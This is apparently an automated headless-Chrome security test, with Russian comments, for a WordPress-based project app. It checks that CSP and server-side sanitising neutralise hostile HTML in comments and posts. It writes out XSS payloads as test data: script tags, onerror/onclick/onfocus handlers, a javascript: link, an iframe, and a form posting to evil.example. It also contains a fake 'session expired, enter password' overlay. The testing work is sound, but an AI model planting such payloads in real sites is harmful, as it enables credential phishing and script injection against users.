// Сценарий в headless Chrome: шаг 7.1. Политика содержимого (CSP) и чужой HTML.
// 1) Экраны владелицы и клиента открываются без ошибок консоли и нарушений CSP.
// 2) Запасная защита: даже если в базу попал опасный HTML (его кладём прямо SQL-ом, мимо очистки), скрипты, обработчики и запросы
//    на чужой узел в браузере не срабатывают.
// 3) Обычный путь: наложение position:fixed из комментария не появляется на экране владелицы.
// Запуск: node tools/stand/browser-sec.mjs
import { execFileSync } from 'node:child_process';
import { mkdirSync } from 'node:fs';
import { Session, BASE, check, summary } from './client.mjs';
import { loadPlaywright } from './pw.mjs';

const { chromium } = loadPlaywright();
const SHOTS = process.env.SHOTS ?? '/tmp/shots';
mkdirSync(SHOTS, { recursive: true });
const sql = (q) => execFileSync('mariadb', ['-h127.0.0.1', '-P3307', '-uroot', 'office', '-N', '-e', q]).toString().trim();

const s = await new Session().login();
const stamp = String(Date.now());
const uw = [...stamp].map((d) => 'бвгджзклмн'[Number(d)]).join('');
const groups = (await s.api('/groups')).data;
const P = (await s.api('/projects', { method: 'POST', body: { title: `Безопасность ${uw}`, group_id: groups[0].id } })).data;
await s.api(`/nodes/${P.id}`, { method: 'PATCH', body: { tabs: { talk: true } } });
const dir = (await s.api(`/projects/${P.id}/tree`)).data.directions[0];
const mk = async (parent_id, title) => (await s.api('/nodes', { method: 'POST', body: { parent_id, title } })).data;
const task = await mk(dir.id, `Задача ${uw}`);
const trap = await mk(dir.id, `Ловушка ${uw}`);
const clogin = `bs${stamp.slice(-7)}`;
const cpass = `Pw-${stamp}-ok`;
const client = (await s.api('/clients', { method: 'POST', body: { login: clogin, email: `${clogin}@example.com`, name: 'Анна', password: cpass, projects: [P.id] } })).data;
const c = await new Session().login(clogin, cpass);
await s.api('/notes', { method: 'POST', body: { node_id: task.id, title: 'Пост', content_html: `<p>Текст ${uw}</p>`, content_md: 'x' } });
await s.api('/checklists', { method: 'POST', body: { node_id: task.id, title: 'Этапы' } });
await s.api('/notes', { method: 'POST', body: { scope: 'wall', node_id: P.id, title: 'Карточка', card_type: 'data', content_html: '<p>x</p>', content_md: 'x' } });
await c.api(`/nodes/${task.id}/comments`, { method: 'POST', body: { content_html: '<p>Обычный вопрос клиента</p>' } });

const browser = await chromium.launch({ args: ['--no-sandbox'] });
const problems = [];
const external = [];
const watch = (pg, tag) => {
  pg.on('pageerror', (e) => problems.push(`${tag}: ${e}`));
  pg.on('console', (m) => { if (m.type() === 'error') problems.push(`${tag}: ${m.text()}`); });
};
const login = async (pg, user, pass) => {
  await pg.goto(BASE + '/wp-login.php');
  await pg.fill('#user_login', user);
  await pg.fill('#user_pass', pass);
  await Promise.all([pg.waitForURL((u) => !u.pathname.includes('wp-login')), pg.click('#wp-submit')]);
  await pg.waitForLoadState('networkidle');
};
const trapRoutes = async (ctx) => {
  await ctx.route(/evil\.example/, (route) => { external.push(route.request().url()); return route.abort(); });
};

const octx = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
await trapRoutes(octx);
const op = await octx.newPage();
watch(op, 'владелица');
await login(op, 'admin', 'admin-pass-1');
const cctx = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
await trapRoutes(cctx);
const cp = await cctx.newPage();
watch(cp, 'клиент');
await login(cp, clogin, cpass);

console.log('Экраны без ошибок консоли и нарушений CSP');
const ownerPages = ['/', `/project/${P.id}/`, `/project/${P.id}/board/`, `/project/${P.id}/wall/`, `/task/${task.id}/`, '/reference', '/archive', '/settings', `/search?q=${encodeURIComponent(uw)}`];
for (const path of ownerPages) {
  await op.goto(BASE + path);
  await op.waitForLoadState('networkidle');
  check(`владелица ${path}: страница открылась, приложение подключено`, (await op.locator('.shell').count()) === 1);
}
const clientPages = ['/', `/project/${P.id}/`, `/task/${task.id}/`, `/search?q=${encodeURIComponent(uw)}`];
for (const path of clientPages) {
  await cp.goto(BASE + path);
  await cp.waitForLoadState('networkidle');
  check(`клиент ${path}: страница открылась`, (await cp.locator('.shell').count()) === 1);
}
// Редактор поста и комментария (Tiptap): создаётся скриптом, ему нужны стили и фокус
await op.goto(`${BASE}/task/${task.id}/`);
await op.locator('[data-note-new]').first().click();
await op.waitForSelector('.editor__body');
check('редактор поста у владелицы открылся', (await op.locator('.editor__body').count()) >= 1);
await cp.goto(`${BASE}/task/${task.id}/`);
await cp.waitForSelector('[data-talk-compose] .editor__body');
await cp.locator('[data-talk-compose] .editor__body').click();
await cp.keyboard.type('Печатаю в облегчённом редакторе');
check('редактор комментария у клиента принимает текст', (await cp.locator('[data-talk-compose] .editor__body').textContent()).includes('Печатаю'));
check('нет ошибок консоли и нарушений CSP на экранах', problems.length === 0, problems.slice(0, 5));

console.log('Запасная защита: опасный HTML лежит в базе (мимо очистки)');
const evilHtml = [
  '<p>Начало</p>',
  '<img src="x" onerror="window.__pwned=1">',
  '<img src="https://evil.example/pixel.gif">',
  '<script>window.__pwned=2</script>',
  '<a href="javascript:window.__pwned=3" id="evil-link">ссылка</a>',
  '<table style="position:fixed;top:0;left:0;width:100%;height:100vh;background:url(https://evil.example/bg.gif)" id="evil-overlay"><tr><td>Сеанс истёк. Введите пароль</td></tr></table>',
  '<div onclick="window.__pwned=4" id="evil-div">клик</div>',
  '<iframe src="https://evil.example/frame"></iframe>',
  '<form action="https://evil.example/post" id="evil-form"><input name="x"><button id="evil-go">Отправить</button></form>',
].join('');
sql(`insert into wp_office_comments (project_id, node_id, author_id, content_html, created_at, updated_at) values (${P.id}, ${trap.id}, ${client.id}, '${evilHtml.replace(/'/g, "''")}', utc_timestamp(), utc_timestamp())`);
external.length = 0;
for (const [who, pg] of [['владелица', op], ['клиент', cp]]) {
  const before = problems.length;
  await pg.goto(`${BASE}/task/${trap.id}/`);
  await pg.waitForLoadState('networkidle');
  await pg.waitForTimeout(500);
  await pg.locator('#evil-div').click({ force: true }).catch(() => {});
  await pg.locator('#evil-link').click({ force: true, noWaitAfter: true }).catch(() => {});
  await pg.waitForTimeout(300);
  const pwned = await pg.evaluate(() => window.__pwned ?? null);
  check(`${who}: скрипты и обработчики из чужого HTML не выполнились`, pwned === null, pwned);
  check(`${who}: запросов на чужой узел нет (картинка, фон, фрейм, форма)`, external.length === 0, external);
  // Остаток, который CSP не закрывает: style-атрибуты разрешены (приложение ими пользуется), так что наложение из style
  // останавливает только очистка на сервере (проверено ниже и в rest-sec.mjs).
  check(`${who}: браузер сообщил о нарушениях CSP (защита сработала)`, problems.slice(before).some((p) => /Content Security Policy|Refused to/.test(p)), problems.slice(before).slice(0, 3));
  check(`${who}: вне блока комментария страница на месте`, (await pg.locator('.shell').count()) === 1 && (await pg.locator('.talk').count()) === 1);
}
problems.length = 0;

console.log('Обычный путь: наложение из комментария не доходит до экрана');
const overlayPayload = '<table style="position:fixed;top:0;left:0;width:100%;height:100vh;background:url(https://evil.example/bg.gif)"><tr><td>Сеанс истёк. Введите пароль</td></tr></table><p>Видимый текст</p>';
const posted = await c.api(`/nodes/${task.id}/comments`, { method: 'POST', body: { content_html: overlayPayload } });
check('сервер принял комментарий, оставив текст', posted.status === 201 && posted.data.html.includes('Видимый текст') && !/style|<table/.test(posted.data.html), posted.data);
await op.goto(`${BASE}/task/${task.id}/`);
await op.waitForLoadState('networkidle');
const fixed = await op.evaluate(() => [...document.querySelectorAll('.talk *')].filter((e) => getComputedStyle(e).position === 'fixed').length);
check('у владелицы в ленте нет элементов с position:fixed, фон-запросов нет', fixed === 0 && external.length === 0, [fixed, external]);
await op.screenshot({ path: `${SHOTS}/7.1-task-owner.png` });
check('нет ошибок консоли на обычном пути', problems.length === 0, problems.slice(0, 5));

console.log('Обычный путь: ячейки и галочки поста (правки сайта, шаг 4)');
const cellPayload = '<table><tbody><tr><td style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:url(https://evil.example/cell.gif)" data-bg="url(https://evil.example/bg.gif)" data-align="center" onclick="window.__pwned=5"><p>Ячейка</p></td></tr></tbody></table>'
  + '<ul data-type="taskList"><li data-type="taskItem" data-checked="true"><label><input type="checkbox" checked autofocus onfocus="window.__pwned=6"></label><div><p>Пункт</p></div></li></ul>';
const cellNote = await s.api('/notes', { method: 'POST', body: { node_id: task.id, title: 'Ячейки', content_html: cellPayload, content_md: 'x' } });
check('сервер сохранил пост без style, адресов и флажка', cellNote.status === 201 && !/style=|url\(|<input|onfocus|onclick/.test(cellNote.data.html) && /data-align="center"/.test(cellNote.data.html), cellNote.data.html);
await op.goto(`${BASE}/task/${task.id}/`);
await op.waitForLoadState('networkidle');
await op.locator(`#note-${cellNote.data.id} td`).click({ force: true }).catch(() => {});
const postFixed = await op.evaluate(() => [...document.querySelectorAll('[data-note-body] *')].filter((e) => getComputedStyle(e).position === 'fixed').length);
check('в ленте у ячейки нет position:fixed, флажков нет, обработчики не сработали', postFixed === 0 && (await op.locator(`#note-${cellNote.data.id} input`).count()) === 0 && await op.evaluate(() => window.__pwned ?? null) === null, postFixed);
await op.locator(`#note-${cellNote.data.id} [data-note-menu]`).click();
await op.locator('.amenu__i', { hasText: 'Править' }).first().click();
await op.waitForSelector(`#note-${cellNote.data.id} .ProseMirror`);
await op.waitForTimeout(300);
check('в редакторе тоже: галочка отмечена, запросов на чужой узел нет', await op.locator(`#note-${cellNote.data.id} li[data-type="taskItem"] input`).isChecked() && external.length === 0 && await op.evaluate(() => window.__pwned ?? null) === null, external);
check('нет ошибок консоли (ячейки и галочки)', problems.length === 0, problems.slice(0, 5));

await browser.close();
summary();
